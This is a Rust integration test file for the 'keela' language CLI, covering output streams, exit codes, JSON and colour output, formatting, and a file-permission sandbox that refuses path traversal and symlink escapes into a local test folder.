//! The command line's contract: what goes to each stream, and the exit code.

use std::fs;
use std::io::Read;
use std::path::{Path, PathBuf};
use std::process::{Command, Output, Stdio};

#[cfg(unix)]
#[path = "cli/folders.rs"]
mod folders;

#[cfg(unix)]
#[path = "cli/imports.rs"]
mod imports;

#[path = "cli/installs.rs"]
mod installs;

#[path = "cli/programs.rs"]
mod programs;

#[cfg(unix)]
#[path = "cli/secrets.rs"]
mod secrets;

fn keela(arguments: &[&str]) -> Output {
    Command::new(env!("CARGO_BIN_EXE_keela")).args(arguments).output().unwrap()
}

/// A folder of its own for one test, which goes away with it.
struct Folder(PathBuf);

impl Folder {
    fn new(name: &str, files: &[(&str, &str)]) -> Self {
        let folder = Self(Path::new(env!("CARGO_TARGET_TMPDIR")).join(name));

        let _ = fs::remove_dir_all(&folder.0);

        fs::create_dir_all(&folder.0).unwrap();

        // Keela warns about a secret that others can read, and not every computer has the same folders above this one.
        folder.set_mode("", 0o700);

        for (file, text) in files {
            let path = folder.0.join(file);

            fs::create_dir_all(path.parent().unwrap()).unwrap();
            fs::write(path, text).unwrap();
        }

        folder
    }

    fn command(&self, arguments: &[&str]) -> Command {
        let mut command = Command::new(env!("CARGO_BIN_EXE_keela"));

        command
            .args(arguments)
            .current_dir(&self.0)
            .env_remove("CLICOLOR_FORCE")
            .env_remove("CLICOLOR")
            .env_remove("NO_COLOR");

        // The cache of whoever runs the tests stays as it is.
        for name in ["XDG_CACHE_HOME", "XDG_DATA_HOME", "HOME", "LOCALAPPDATA"] {
            command.env(name, self.0.join(".cache"));
        }

        command
    }

    /// Runs a command here, and returns its exit code, its result, and what it says beside it.
    fn run(&self, arguments: &[&str]) -> (i32, String, String) {
        let output = self.command(arguments).output().unwrap();

        // Windows writes its own separator between folders.
        let text = |bytes| String::from_utf8(bytes).unwrap().replace('\\', "/");

        (output.status.code().unwrap(), text(output.stdout), text(output.stderr))
    }

    /// The whole path of a file, or of the folder, as Keela shows it. Windows puts `\\?\` before it.
    fn shown(&self, file: &str) -> String {
        let folder = self.0.canonicalize().unwrap();
        let path = if file.is_empty() { folder } else { folder.join(file) };

        let path = path.to_str().unwrap();

        path.strip_prefix(r"\\?\").unwrap_or(path).to_owned()
    }

    fn read(&self, file: &str) -> String {
        fs::read_to_string(self.0.join(file)).unwrap()
    }

    #[cfg(unix)]
    fn set_mode(&self, file: &str, mode: u32) {
        use std::os::unix::fs::PermissionsExt;

        fs::set_permissions(self.0.join(file), fs::Permissions::from_mode(mode)).unwrap();
    }

    #[cfg(not(unix))]
    fn set_mode(&self, _file: &str, _mode: u32) {}
}

impl Drop for Folder {
    fn drop(&mut self) {
        let _ = fs::remove_dir_all(&self.0);
    }
}

const PAGE: &str = "https://github.com/krabblab/keela/blob/main/keela-handbook/errors.md";

#[test]
fn version_prints_the_name_and_number() {
    let expected = format!("keela {}\n", env!("CARGO_PKG_VERSION"));

    for arguments in [["version"], ["--version"]] {
        let output = keela(&arguments);

        assert!(output.status.success());
        assert_eq!(String::from_utf8(output.stdout).unwrap(), expected);
        assert!(output.stderr.is_empty());
    }
}

#[test]
fn an_unknown_command_is_a_usage_error_on_standard_error() {
    let output = keela(&["pinch"]);

    assert_eq!(output.status.code(), Some(2));
    assert!(output.stdout.is_empty());
    assert!(String::from_utf8(output.stderr).unwrap().contains("'pinch'"));
}

/// Colors help whoever wants them, and nobody has to clean them out of a file.
#[cfg(target_os = "linux")]
#[test]
fn only_a_terminal_that_wants_colors_gets_them() {
    let folder = Folder::new("colors", &[("main.keela", "const a = b\n")]);

    let check = |variable: Option<(&str, &str)>| {
        let mut command = folder.command(&["check"]);

        // The log of a build shows colors whatever its terminal is, so this is not about one.
        command.env_remove("CI").env("TERM", "xterm-256color").envs(variable);

        colored_in_terminal(command, "")
    };

    let colored = check(None);

    // The place is dim, the message bold, and the code and the mark are red.

    assert!(colored.contains("\u{1b}[2mmain.keela:1:11:\u{1b}[0m \u{1b}[1m"), "{colored:?}");
    assert!(colored.contains("\u{1b}[31m[K201]\u{1b}[0m"), "{colored:?}");
    assert!(colored.contains("\u{1b}[31m^\u{1b}[0m"), "{colored:?}");

    for variable in [("NO_COLOR", "1"), ("TERM", "dumb")] {
        assert!(!check(Some(variable)).contains('\u{1b}'), "{variable:?}");
    }

    assert!(!folder.run(&["check"]).1.contains('\u{1b}'));
}

/// An older terminal reads the numbers of a color it does not know as something else.
#[cfg(target_os = "linux")]
#[test]
fn the_exact_brand_color_needs_a_terminal_that_knows_it() {
    let folder = Folder::new("shades", &[]);

    let help = |says: Option<&str>| {
        let mut command = folder.command(&["--help"]);

        command.env_remove("COLORTERM").env_remove("CI").env("TERM", "xterm-256color");
        command.envs(says.map(|says| ("COLORTERM", says)));

        colored_in_terminal(command, "")
    };

    for says in ["truecolor", "24bit"] {
        let shown = help(Some(says));

        assert!(shown.contains("\u{1b}[38;2;44;145;134m▌ Usage\u{1b}[0m"), "{shown:?}");
        assert!(!shown.contains("38;5;"), "{shown:?}");
    }

    for says in [None, Some(""), Some("yes")] {
        let shown = help(says);

        assert!(shown.contains("\u{1b}[38;5;30m▌ Usage\u{1b}[0m"), "{shown:?}");
        assert!(!shown.contains("38;2;"), "{shown:?}");
    }
}

/// A banner in pieces says nothing, and nobody wants one in a file.
#[cfg(target_os = "linux")]
#[test]
fn the_banner_needs_a_terminal_with_room() {
    let folder = Folder::new("banner", &[]);

    let with = |columns: u32| {
        let mut command = Command::new("sh");
        let script = format!("stty rows 24 cols {columns} && exec \"$1\" --help");

        command.current_dir(&folder.0).args(["-c", &script, "sh", env!("CARGO_BIN_EXE_keela")]);
        command_in_terminal(command, "")
    };

    assert!(with(80).contains("██╗  ██╗███████╗"));

    let narrow = with(30);

    assert!(!narrow.contains("██╗") && narrow.contains("▌ Set Up Agents"), "{narrow}");

    // The terminal wraps it, so nothing is left out.

    assert!(
        narrow.contains("build    Make one executable from a program, or the files of a setup")
    );

    assert!(!folder.run(&["--help"]).1.contains("██╗"));
}

#[test]
fn no_command_shows_the_help() {
    let output = keela(&[]);

    assert_eq!(output.status.code(), Some(2));

    assert!(
        String::from_utf8(output.stderr).unwrap().contains("▌ Usage\nkeela <command> [options]\n")
    );
}

#[test]
fn check_shows_each_mistake_in_its_line() {
    let folder = Folder::new(
        "check",
        &[
            ("team/main.keela", "use names.first\n\nfn main() {\n\tprint(nmae)\n}\n"),
            ("team/names.keela", "pub const first = \"\u{6f22}\u{202e}\" + 2\n"),
        ],
    );

    let expected = format!(
        "team/main.keela:4:8: there is no `nmae` here [K201]
  4 |  print(nmae)
    |        ^^^^
Give it a value with `const nmae = ...`, or bring it with `use`.

team/names.keela:1:19: this adds numbers, and here is a String [K309]
  1 | pub const first = \"\u{6f22}\u{fffd}\" + 2
    |                   ^^^^^
Put strings together in one, as in `\"{{first}}{{second}}\"`.

2 mistakes. Read about K201 on {PAGE}#k201
"
    );

    assert_eq!(folder.run(&["check", "team/main.keela"]), (1, expected, String::new()));
}

#[test]
fn check_says_when_all_is_well() {
    let folder = Folder::new("well", &[("main.keela", "fn main() {}\n")]);

    assert_eq!(folder.run(&["check"]), (0, "No mistakes in 1 file.\n".into(), String::new()));
}

#[test]
fn check_works_out_what_stands_at_the_top() {
    let folder = Folder::new("constants", &[("main.keela", "const none_left = 1 / 0\n")]);
    let (code, text, _) = folder.run(&["check"]);

    assert_eq!(code, 1);
    assert!(text.starts_with("main.keela:1:19: this divides by zero [K702]\n"), "{text}");
}

#[test]
fn run_prints_what_the_program_prints_and_nothing_else() {
    let source = "use names.first\n\nfn main() { print(first) }\n";

    let folder = Folder::new(
        "run",
        &[("team/main.keela", source), ("team/names.keela", "pub const first = \"ada\"\n")],
    );

    // The second time it comes from the cache.
    for _ in 0..2 {
        let expected = (0, "ada\n".to_owned(), String::new());

        assert_eq!(folder.run(&["run", "team/main.keela"]), expected);
    }

    let (code, text, _) = folder.run(&["run", "team/main.keela", "--json"]);
    let (printed, result) = text.split_once('\n').unwrap();
    let result: serde_json::Value = serde_json::from_str(result).unwrap();

    assert_eq!((code, printed), (0, "ada"));
    assert_eq!(result["command"], "run");
    assert_eq!(result["ok"], true);
}

/// The files in a folder and those in it.
fn files_in(folder: &Path) -> Vec<PathBuf> {
    let paths = fs::read_dir(folder).unwrap().map(|file| file.unwrap().path());

    paths.flat_map(|path| if path.is_dir() { files_in(&path) } else { vec![path] }).collect()
}

#[test]
fn run_uses_the_program_that_it_kept() {
    let folder = Folder::new(
        "kept",
        &[
            ("one.keela", "fn main() { print(\"one\") }\n"),
            ("two.keela", "fn main() { print(\"two\") }\n"),
        ],
    );

    assert_eq!(folder.run(&["run", "one.keela"]).1, "one\n");

    let one = files_in(&folder.0.join(".cache")).pop().unwrap();

    assert_eq!(folder.run(&["run", "two.keela"]).1, "two\n");

    let two = files_in(&folder.0.join(".cache")).into_iter().find(|path| *path != one).unwrap();

    // Only somebody who looks there can print the wrong word now.
    fs::copy(two, one).unwrap();

    assert_eq!(folder.run(&["run", "one.keela"]).1, "two\n");
}

#[test]
fn run_keeps_the_end_of_a_program_apart_from_its_output() {
    let source = "fn main() -> Result {\n  print(\"before\")\n  return failed(\"No luck\")\n}\n";
    let folder = Folder::new("ended", &[("main.keela", source)]);

    let expected = format!(
        "main.keela:3:10: No luck [K705]
  3 |   return failed(\"No luck\")
    |          ^^^^^^^^^^^^^^^^^

1 mistake. Read about K705 on {PAGE}#k705
"
    );

    // What stops a program is often no mistake in its source.
    let expected = expected.replace("1 mistake. ", "");

    assert_eq!(folder.run(&["run"]), (1, "before\n".to_owned(), expected));
}

#[test]
fn run_does_not_begin_with_a_mistake_or_without_a_beginning() {
    let cases = [
        ("fn main() {\n  print(\"before\")\n  print(nmae)\n}\n", "main.keela:3:9: ", "[K201]"),
        ("fn other() {}\n", "main.keela:1:1: nothing here says where", "[K706]"),
        ("fn main(name: String) { print(name) }\n", "main.keela:1:9: nobody gives", "[K706]"),
    ];

    for (source, start, code) in cases {
        let folder = Folder::new("beginning", &[("main.keela", source)]);
        let (exit, text, errors) = folder.run(&["run"]);

        assert_eq!((exit, errors.as_str()), (1, ""), "{source}");
        assert!(text.starts_with(start) && text.contains(code), "{text}");
    }
}

#[test]
fn run_takes_no_more_memory_than_it_may() {
    let source = "fn main() {
  var all = [\"\"]
  while true { all = all.add(\"{all.length()}\") }
}
";

    let folder = Folder::new("memory", &[("main.keela", source)]);
    let (code, _, errors) = folder.run(&["run", "--memory", "5"]);

    assert_eq!(code, 1);
    assert!(errors.contains("this needs more than 5 MB of memory [K704]"), "{errors}");
    assert_eq!(folder.run(&["run", "--memory", "0"]).0, 2);
}

#[test]
fn a_program_ends_quietly_when_nobody_reads_any_more() {
    let source = "fn main() { while true { print(\"again\") } }\n";
    let folder = Folder::new("unread", &[("main.keela", source)]);
    let mut command = folder.command(&["run"]);

    let mut running = command.stdout(Stdio::piped()).stderr(Stdio::piped()).spawn().unwrap();

    let mut start = [0; 6];

    running.stdout.take().unwrap().read_exact(&mut start).unwrap();

    let ended = running.wait_with_output().unwrap();

    assert_eq!(&start, b"again\n");
    assert_eq!((ended.status.code(), ended.stderr), (Some(0), Vec::new()));
}

#[test]
fn a_long_line_is_cut_around_its_mistake() {
    let line = format!("const a = [\"{}\", nmae, \"{}\"]\n", "x".repeat(200), "y".repeat(200));
    let folder = Folder::new("long", &[("main.keela", line.as_str())]);
    let (_, text, _) = folder.run(&["check"]);
    let lines: Vec<_> = text.lines().collect();

    assert!(lines[1].starts_with("  1 | ...xxx") && lines[1].ends_with("yyy..."), "{text}");
    assert_eq!(lines[1].find("nmae"), lines[2].find('^'), "{text}");
}

#[test]
fn a_file_that_is_not_there_has_its_own_exit_code() {
    let folder = Folder::new("missing", &[]);

    let expected = (3, String::new(), "There is no file main.keela. [K001]\n".to_owned());

    assert_eq!(folder.run(&["check"]), expected);
    assert_eq!(folder.run(&["fmt", "main.keela"]).0, 3);
}

#[test]
fn json_keeps_its_shape() {
    let folder = Folder::new("json", &[("main.keela", "const a: String = 1\n")]);

    let expected = format!(
        r#"{{"version":1,"command":"check","ok":false,"complete":true,"errors":[{{"code":"K301","message":"expected a String, found an Int","help":"Put it into a string, as in `\"{{...}}\"`","file":"main.keela","start":{{"line":1,"column":19}},"end":{{"line":1,"column":20}},"explanation":"{PAGE}#k301"}}]}}"#
    );

    let raw = folder.command(&["check", "--json"]).output().unwrap();

    assert_eq!(String::from_utf8(raw.stdout).unwrap(), expected + "\n");

    let expected = format!(
        r#"{{"version":1,"command":"check","ok":false,"complete":false,"errors":[{{"code":"K001","message":"there is no file no.keela","help":null,"file":"no.keela","start":null,"end":null,"explanation":"{PAGE}#k001"}}]}}"#
    );

    assert_eq!(folder.run(&["--json", "check", "no.keela"]), (3, expected + "\n", String::new()));

    let expected =
        r#"{"version":1,"command":"fmt","ok":true,"complete":true,"errors":[],"changed":[]}"#;

    assert_eq!(folder.run(&["fmt", "--json"]), (0, format!("{expected}\n"), String::new()));

    let version = env!("CARGO_PKG_VERSION");
    let formats = format!(r#""keela":"{version}","language":1,"protocol":3,"state":1"#);

    let expected = format!(
        r#"{{"version":1,"command":"version","ok":true,"complete":true,"errors":[],{formats}}}"#
    );

    assert_eq!(folder.run(&["version", "--json"]), (0, expected + "\n", String::new()));
}

#[test]
fn fmt_changes_only_what_it_should() {
    let folder = Folder::new(
        "fmt",
        &[
            ("main.keela", "const  a=1"),
            ("good.keela", "const a = 1\n"),
            ("team/other.keela", "const b   = 2\n"),
            (".hidden/tool.keela", "const  c=1"),
            ("notes.txt", "const  d=1"),
        ],
    );

    let listed = "▌ Not Formatted\n├─ main.keela\n└─ team/other.keela\n\n2 files are not formatted. Run the same command without `--check`.\n";

    assert_eq!(folder.run(&["fmt", "--check"]), (1, listed.into(), String::new()));
    assert_eq!(folder.read("main.keela"), "const  a=1");

    assert_eq!(
        folder.run(&["fmt"]),
        (
            0,
            "▌ Formatted\n├─ main.keela\n└─ team/other.keela\n\nFormatted 2 files.\n".into(),
            String::new()
        )
    );

    assert_eq!(folder.read("main.keela"), "const a = 1\n");
    assert_eq!(folder.read("team/other.keela"), "const b = 2\n");
    assert_eq!(folder.read(".hidden/tool.keela"), "const  c=1");
    assert_eq!(folder.read("notes.txt"), "const  d=1");

    let again = (0, "3 files are formatted already.\n".to_owned(), String::new());

    assert_eq!(folder.run(&["fmt"]), again);
    assert_eq!(fs::read_dir(&folder.0).unwrap().count(), 5, "a file was left behind");
}

#[test]
fn check_says_what_it_did_not_look_at() {
    let folder = Folder::new(
        "early",
        &[
            ("main.keela", "const b: Int = \"x\"\nlet c = 1\n"),
            ("many.keela", &"const a: Int = b\n".repeat(150)),
        ],
    );

    let (code, text, _) = folder.run(&["check"]);

    assert!(code == 1 && text.starts_with("main.keela:2:1:"), "{text}");
    assert!(text.ends_with("\nTypes are checked once it is fixed.\n"), "{text}");

    let (_, text, _) = folder.run(&["check", "many.keela"]);

    assert!(text.contains("\n100 mistakes."), "{text}");
    assert!(text.ends_with("No more than 100 are shown for a program or file.\n"), "{text}");
}

#[test]
fn a_file_is_formatted_once_whatever_it_is_called() {
    let folder = Folder::new("twice", &[("main.keela", "const  a = 1\n")]);
    let (code, text, _) = folder.run(&["fmt", "--check", ".", "./main.keela", "main.keela"]);

    assert_eq!(code, 1);

    assert!(
        text.starts_with("▌ Not Formatted\n└─ main.keela\n\n1 file is not formatted."),
        "{text}"
    );
}

#[test]
fn fmt_says_nothing_about_files_it_could_not_look_for() {
    let folder = Folder::new("nothing", &[("a.txt", "")]);
    let (code, text, errors) = folder.run(&["fmt", "nofile.keela"]);

    assert!(code == 3 && text.is_empty() && errors.contains("nofile.keela"), "{text}{errors}");
    assert_eq!(folder.run(&["fmt"]), (0, "No Keela files found.\n".into(), String::new()));
}

#[cfg(unix)]
#[test]
fn a_file_is_written_where_no_other_can_be_made() {
    use std::os::unix::fs::PermissionsExt;

    let folder = Folder::new("closed", &[("in/main.keela", "const  a = 1\n")]);
    let inside = folder.0.join("in");
    let long = format!("{}.keela", "a".repeat(245));

    fs::write(folder.0.join(&long), "const  a = 1\n").unwrap();
    fs::set_permissions(&inside, fs::Permissions::from_mode(0o555)).unwrap();

    let (code, _, errors) = folder.run(&["fmt"]);

    fs::set_permissions(&inside, fs::Permissions::from_mode(0o755)).unwrap();

    assert!(code == 0 && errors.is_empty(), "{errors}");
    assert_eq!(folder.read("in/main.keela"), "const a = 1\n");
    assert_eq!(folder.read(&long), "const a = 1\n");
}

#[cfg(unix)]
#[test]
fn every_name_of_a_file_shows_the_new_text() {
    let folder = Folder::new("names", &[("main.keela", "const  a = 1\n")]);

    fs::hard_link(folder.0.join("main.keela"), folder.0.join("other")).unwrap();

    assert_eq!(folder.run(&["fmt"]).0, 0);
    assert_eq!(folder.read("other"), "const a = 1\n");
}

#[test]
fn a_file_with_a_mistake_does_not_stop_the_others() {
    let folder = Folder::new("mixed", &[("a.keela", "const a = \n"), ("b.keela", "const  b=1\n")]);

    let (code, text, _) = folder.run(&["fmt"]);

    assert_eq!(code, 1);
    assert!(text.contains("a.keela:1:10:") && text.ends_with("Formatted 1 file.\n"), "{text}");
    assert_eq!(folder.read("a.keela"), "const a = \n");
    assert_eq!(folder.read("b.keela"), "const b = 1\n");
}

#[test]
fn a_protected_file_is_left_alone() {
    let folder = Folder::new("protected", &[("main.keela", "const  a=1")]);
    let path = folder.0.join("main.keela");
    let mut permissions = path.metadata().unwrap().permissions();

    permissions.set_readonly(true);
    fs::set_permissions(&path, permissions.clone()).unwrap();

    let (code, _, said) = folder.run(&["fmt"]);

    assert_eq!(code, 3);
    assert!(said.contains("main.keela cannot be written") && said.contains("[K005]"), "{said}");
    assert_eq!(folder.read("main.keela"), "const  a=1");

    // Windows does not remove a protected file.
    #[allow(clippy::permissions_set_readonly_false, reason = "the file goes away right after")]
    permissions.set_readonly(false);
    fs::set_permissions(&path, permissions).unwrap();
}

#[cfg(unix)]
#[test]
fn a_link_and_the_permissions_of_its_file_stay() {
    use std::os::unix::fs::{PermissionsExt, symlink};

    let folder = Folder::new("link", &[("real.keela", "const  a=1")]);
    let real = folder.0.join("real.keela");

    fs::set_permissions(&real, fs::Permissions::from_mode(0o640)).unwrap();
    symlink("real.keela", folder.0.join("link.keela")).unwrap();

    assert_eq!(folder.run(&["fmt", "link.keela"]).0, 0);
    assert!(folder.0.join("link.keela").is_symlink());
    assert_eq!(folder.read("real.keela"), "const a = 1\n");
    assert_eq!(real.metadata().unwrap().permissions().mode() & 0o777, 0o640);
}

#[test]
fn color_follows_the_terminal() {
    let folder = Folder::new("color", &[("main.keela", "const a: String = 1\n")]);

    let colored = |name: &str| {
        let output = folder.command(&["check"]).env(name, "1").output().unwrap();

        output.stdout.contains(&0x1b)
    };

    assert!(colored("CLICOLOR_FORCE"));
    assert!(!colored("NO_COLOR"));
    assert!(!colored("UNRELATED"));
}

/// Keela never calls home. Without any network, every command does the same.
#[cfg(target_os = "linux")]
#[test]
fn every_command_works_without_a_network() {
    let folder = Folder::new("offline", &[("main.keela", "fn main() {}\n")]);

    // An own user is enough on most machines, and others let an administrator do it.
    let ways: [&[&str]; 2] = [&["unshare", "-rn"], &["sudo", "-n", "unshare", "-n"]];

    let alone = |way: &[&str], command: &[&str]| {
        let output =
            Command::new(way[0]).args(&way[1..]).args(command).current_dir(&folder.0).output();

        output.is_ok_and(|output| output.status.success())
    };

    let Some(way) = ways.into_iter().find(|way| alone(way, &["true"])) else {
        assert!(std::env::var_os("CI").is_none(), "CI has to run this test");
        eprintln!("skipped: this machine does not allow a process without a network");

        return;
    };

    for command in [&["check"][..], &["fmt"], &["fmt", "--check"], &["run"], &["version"]] {
        let command = [&[env!("CARGO_BIN_EXE_keela")], command].concat();

        assert!(alone(way, &command), "{command:?} needs a network");
    }
}

/// Runs `main` with some permissions, and gives what it printed.
fn uses_files(folder: &Folder, allow: &str, main: &str) -> String {
    let source = format!("allow {{\n{allow}\n}}\n\nfn main() -> Result {{\n{main}\n}}\n");

    fs::write(folder.0.join("main.keela"), source).unwrap();

    let (_, text, errors) = folder.run(&["run", "--allow"]);

    text + &errors
}

#[test]
fn a_program_uses_the_files_it_may() {
    let folder = Folder::new(
        "files",
        &[("notes/b.md", "two\n"), ("notes/a/c.md", "three"), ("team.md", "ada")],
    );

    let text = uses_files(
        &folder,
        "read = [\"notes\", \"team.md\", \"new/deep\"], write = [\"new/deep\", \"team.md\"]",
        r#"
  print("{files.list("notes")?.join(" ")} {files.read("notes/./a/../b.md")?.trim()}")
  files.write("new/deep/er/x.md", "a longer text")?
  files.write("new/deep/er/x.md", "short")?
  print("{files.read("new/deep/er/x.md")?} {files.list("new/deep")?.join(" ")}")
  files.write("team.md", "{files.read("team.md")?} and bob")?
  files.remove("new/deep/er/x.md")?
  files.remove("new/deep/er")?
  print("{files.list("new/deep")?.length()}")"#,
    );

    assert_eq!(text, "a/ b.md two\nshort er/\n0\n");
    assert_eq!(folder.read("team.md"), "ada and bob");
}

#[test]
fn a_program_uses_no_other_files() {
    let folder = Folder::new(
        "no-files",
        &[("notes/a.md", "a"), ("notes2/b.md", "b"), ("team.md", "ada"), ("team.md.old", "old")],
    );

    fs::write(folder.0.join("notes/bytes"), [0xff, 0xfe]).unwrap();

    let tries = [
        ("files.read(\"notes2/b.md\")", "may not read `notes2/b.md`. Add it to `read = [...]`"),
        ("files.read(\"notes/../team.md.old\")", "may not read `notes/../team.md.old`"),
        ("files.read(\"/none/of/this\")", "may not read `/none/of/this`"),
        ("files.read(\"team.md.old/inside\")", "may not read `team.md.old/inside`"),
        ("files.read(\"//none.example/a\")", "may not read `//none.example/a`"),
        ("files.read(\"\")", "cannot read ``: this is no path of a file"),
        ("files.list(\".\")", "may not read `.`"),
        ("files.write(\"notes/a.md\", \"b\")", "may not change `notes/a.md`. Add it to `write"),
        ("files.write(\"../out.md\", \"b\")", "may not change `../out.md`"),
        ("files.remove(\"notes/a.md\")", "may not change `notes/a.md`"),
        ("files.remove(\"notes/..\")", "may not change `notes/..`"),
        ("files.write(\"reports/b.md/\", \"b\")", "cannot change `reports/b.md/`: it is a folder"),
        (
            "files.remove(\"reports/new/..\")",
            "cannot change `reports/new/..`: the permission is for what is in this folder",
        ),
        ("files.read(\"reports/a.md\")", "may not read `reports/a.md`"),
        ("files.read(\"notes/none.md\")", "cannot read `notes/none.md`: it is not there"),
        (
            "files.read(\"notes\")",
            "cannot read `notes`: it is a folder. `files.list` gives its names",
        ),
        (
            "files.list(\"team.md\")",
            "cannot read `team.md`: it is a file. Read it with `files.read`",
        ),
        ("files.read(\"notes/bytes\")", "cannot read `notes/bytes`: it is not text"),
        ("files.write(\"reports\", \"b\")", "cannot change `reports`: it is a folder"),
        ("files.remove(\"reports\")", "and not for the folder itself"),
        ("files.remove(\"reports/full\")", "cannot change `reports/full`: the folder is not empty"),
    ];

    fs::create_dir_all(folder.0.join("reports/full")).unwrap();
    fs::write(folder.0.join("reports/full/a.md"), "a").unwrap();

    for (code, wanted) in tries {
        let main = format!("  {code} else error {{ print(error.message) }}");

        let allow = "read = [\"notes\", \"team.md\"], write = [\"reports\"]";
        let text = uses_files(&folder, allow, &main);

        assert!(text.contains(wanted), "{code}: {text}");
    }

    assert_eq!(folder.read("notes/a.md"), "a");
}

#[test]
fn a_program_does_not_remove_the_folder_it_may_use() {
    let folder = Folder::new("whole-folder", &[]);
    let inside = folder.0.join("inside");

    fs::create_dir(&inside).unwrap();

    let source = r#"allow { write = ["."] }

fn main() {
  for path in [".", "./"] {
    files.remove(path) else error { print(error.message) }
  }
}
"#;

    fs::write(folder.0.join("main.keela"), source).unwrap();

    let ran = folder.command(&["run", "--allow", "../main.keela"]).current_dir(&inside).output();
    let text = String::from_utf8(ran.unwrap().stdout).unwrap();

    assert_eq!(text.matches("and not for the folder itself").count(), 2, "{text}");
    assert!(inside.is_dir());
}

#[test]
fn only_the_main_file_asks() {
    let folder = Folder::new(
        "asks-elsewhere",
        &[
            ("main.keela", "use team.note\n\nfn main() { print(note()) }\n"),
            (
                "team.keela",
                "allow { read = [\"team.keela\"] }\n\npub fn note() -> String {\n  return files.read(\"team.keela\") else error { error.message }\n}\n",
            ),
        ],
    );

    let (code, text, errors) = folder.run(&["run"]);

    assert_eq!((code, errors.as_str()), (0, ""));
    assert!(text.contains("may not read `team.keela`"), "{text}");
}

#[cfg(unix)]
#[test]
fn a_link_does_not_lead_out_of_what_a_program_may_use() {
    use std::os::unix::fs::symlink;

    let folder = Folder::new("links", &[("notes/a.md", "a"), ("secret/key", "k")]);
    let at = |path: &str| folder.0.join(path);

    symlink("../secret/key", at("notes/key")).unwrap();
    symlink("../secret", at("notes/folder")).unwrap();
    symlink("../secret/new", at("notes/new")).unwrap();
    symlink("a.md", at("notes/inside")).unwrap();

    let allow = "read = [\"notes\"], write = [\"notes\"]";

    let text = uses_files(
        &folder,
        allow,
        r#"
  for path in ["notes/key", "notes/folder/key", "notes/inside"] {
    print(files.read(path) else error { error.message })
  }

  files.write("notes/new", "x") else error { print(error.message) }
  files.write("notes/folder/more/new", "x") else error { print(error.message) }
  files.remove("notes/folder/key") else error { print(error.message) }
  files.remove("notes/key")?"#,
    );

    let lines: Vec<_> = text.lines().collect();

    assert_eq!(lines.len(), 6, "{text}");
    assert!(lines[0].contains("/secret/key`, where `notes/key` leads"), "{text}");
    assert!(lines[1].contains("/secret/key`, where `notes/folder/key` leads"), "{text}");
    assert_eq!(lines[2], "a");
    assert!(lines[3].contains("/secret/new`, where `notes/new` leads"), "{text}");
    assert!(lines[4].contains("may not change"), "{text}");
    assert!(lines[5].contains("may not change"), "{text}");

    // Only the link went away.

    assert_eq!(folder.read("secret/key"), "k");
    assert_eq!(fs::read_dir(at("secret")).unwrap().count(), 1);
    assert!(at("notes/key").symlink_metadata().is_err());
}

#[cfg(unix)]
#[test]
fn a_link_does_not_tell_what_is_outside() {
    use std::os::unix::fs::symlink;

    let folder = Folder::new("tells", &[("notes/a.md", "a"), ("secret/key", "k")]);
    let at = |path: &str| folder.0.join(path);

    symlink("../secret", at("notes/out")).unwrap();
    symlink("out", at("notes/further")).unwrap();
    symlink("round", at("notes/round")).unwrap();

    // By its whole path a link can come back in, and is then as good as any other.
    symlink(at("notes/a.md"), at("notes/back")).unwrap();

    let text = uses_files(
        &folder,
        "read = [\"notes\"]",
        r#"
  for end in ["key", "key/x", "none", "none/x"] {
    for link in ["out", "further"] {
      print(files.read("notes/{link}/{end}") else error { error.message })
    }

    print(files.read("notes/../secret/{end}") else error { error.message })
  }

  print(files.read("notes/none/../a.md")?)
  print(files.read("notes/back")?)
  print(files.read("notes/round") else error { error.message })"#,
    );

    let lines: Vec<_> = text.lines().collect();

    assert_eq!(lines.len(), 15, "{text}");

    for (answers, end) in lines[..12].chunks(3).zip(["key", "key/x", "none", "none/x"]) {
        for (answer, link) in answers.iter().zip(["out", "further"]) {
            let wanted = format!("/secret/{end}`, where `notes/{link}/{end}` leads. Add that to");

            assert!(answer.starts_with("this program may not read `/"), "{text}");
            assert!(answer.contains(&wanted), "{text}");
        }

        assert!(answers[2].contains("may not read `notes/../secret/"), "{text}");
    }

    assert_eq!(lines[12..14], ["a", "a"]);
    assert!(lines[14].starts_with("cannot read `notes/round`"), "{text}");
}

#[cfg(target_os = "linux")]
#[test]
fn a_write_that_fails_leaves_the_file_before_it() {
    let source = format!(
        "allow {{ write = [\"big\"] }}\n\nfn main() {{\n  files.write(\"big\", \"{}\") else error {{ print(error.message) }}\n}}\n",
        "new".repeat(5000)
    );

    let before = "old".repeat(2000);
    let folder = Folder::new("full", &[("main.keela", source.as_str()), ("big", &before)]);

    // A limit for the size of files ends a write halfway, as a full disk does.
    let ran = Command::new("sh")
        .args([
            "-c",
            "trap '' XFSZ; ulimit -f 8; exec \"$0\" run --allow",
            env!("CARGO_BIN_EXE_keela"),
        ])
        // The limit would cut off the numbers of a coverage run too, which then has none at all.
        .env("LLVM_PROFILE_FILE", "/dev/null")
        .current_dir(&folder.0)
        .output()
        .unwrap();

    let text = String::from_utf8(ran.stdout).unwrap();

    assert!(text.contains("cannot change `big`"), "{text}");
    assert_eq!(folder.read("big"), before);
    assert_eq!(fs::read_dir(&folder.0).unwrap().count(), 2, "nothing else stays");
}

#[cfg(unix)]
#[test]
fn a_file_keeps_who_may_use_it() {
    use std::os::unix::fs::PermissionsExt;

    let folder = Folder::new("modes", &[("run.sh", "old"), ("fixed", "old"), ("closed/a", "old")]);

    let set = |path: &str, mode: u32| {
        fs::set_permissions(folder.0.join(path), fs::Permissions::from_mode(mode)).unwrap();
    };

    set("run.sh", 0o750);
    set("fixed", 0o440);
    set("closed", 0o500);

    let text = uses_files(
        &folder,
        "write = [\".\"]",
        r#"
  files.write("run.sh", "new")?
  files.write("closed/a", "new")?
  files.write("fixed", "new") else error { print(error.message) }"#,
    );

    set("closed", 0o700);

    let mode = folder.0.join("run.sh").metadata().unwrap().permissions().mode();

    assert_eq!(text, "cannot change `fixed`: the system does not let this user\n");
    assert_eq!((folder.read("run.sh").as_str(), mode & 0o777), ("new", 0o750));
    assert_eq!(folder.read("closed/a"), "new");
    assert_eq!(folder.read("fixed"), "old");
}

#[cfg(unix)]
#[test]
fn a_pipe_does_not_keep_a_program_waiting() {
    let folder = Folder::new("pipe", &[]);

    assert!(Command::new("mkfifo").arg(folder.0.join("pipe")).status().unwrap().success());

    let text = uses_files(&folder, "read = [\".\"]", "  files.read(\"pipe\")?");

    assert!(text.contains("cannot read `pipe`: it is no ordinary file"), "{text}");
}

#[cfg(unix)]
#[test]
fn a_command_does_not_outlive_its_program() {
    let folder = Folder::new("outlives", &[]);

    // It waits for its own child, because a shell looks at a signal only after a command that it runs
    // in front, and one that arrives just before that command would be seen a minute later.
